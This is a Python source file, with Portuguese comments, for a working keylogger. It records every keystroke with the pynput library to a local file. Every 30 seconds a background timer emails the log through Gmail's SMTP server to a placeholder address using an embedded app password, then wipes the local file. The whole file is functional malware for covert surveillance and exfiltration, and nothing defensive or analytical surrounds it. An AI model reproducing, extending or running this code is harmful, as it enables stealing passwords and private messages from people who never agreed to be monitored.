import os
import smtplib
import ssl
from email.message import EmailMessage
from threading import Timer
from pynput import keyboard

user = "seuemail@gmail.com"
password = "insi rasu asen haki"
keyloggerlog = "keylogger.txt"
sleep = 30

ignorate = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.shift_l,
    keyboard.Key.ctrl,
    keyboard.Key.ctrl_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.alt,
    keyboard.Key.alt_r,
    keyboard.Key.alt_l,
    keyboard.Key.cmd,
    keyboard.Key.cmd_r,
    keyboard.Key.cmd_l,
    keyboard.Key.caps_lock,
}


def on_press(key):
    try:
        with open(keyloggerlog, "a", encoding="utf-8") as f:
            f.write(key.char)
    except AttributeError:
        with open(keyloggerlog, "a", encoding="utf-8") as f:
            if key == keyboard.Key.space:
                f.write(" ")
            elif key == keyboard.Key.enter:
                f.write("\n")
            elif key == keyboard.Key.backspace:
                f.write("[BACKSPACE]")
            elif key == keyboard.Key.tab:
                f.write("[TAB]")
            elif key == keyboard.Key.esc:
                f.write("[ESC]")
            elif key in ignorate:
                pass
            else:
                f.write(f"[{key}] ")


def send_email():
    if os.path.exists(keyloggerlog) and os.path.getsize(keyloggerlog) > 0:
        with open(keyloggerlog, "r", encoding="utf-8") as f:
            content = f.read()

        msg = EmailMessage()
        msg["Subject"] = "KeyLogger"
        msg["From"] = user
        msg["To"] = user
        msg.set_content(content)

        context = ssl.create_default_context()
        server_smtp = "smtp.gmail.com"

        try:
            with smtplib.SMTP_SSL(server_smtp, 465, context=context) as servidor:
                servidor.login(user, password)
                servidor.send_message(msg)

            # Limpa o arquivo local após o envio bem-sucedido
            open(keyloggerlog, "w").close()

        except Exception as e:
            print(f"Erro ao enviar e-mail: {e}")

    # Agenda a próxima execução em segundo plano
    timer = Timer(sleep, send_email)
    timer.daemon = True
    timer.start()


#inicia o ciclo de envio em segundo plano ANTES de travar o script no listener
send_email()

with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
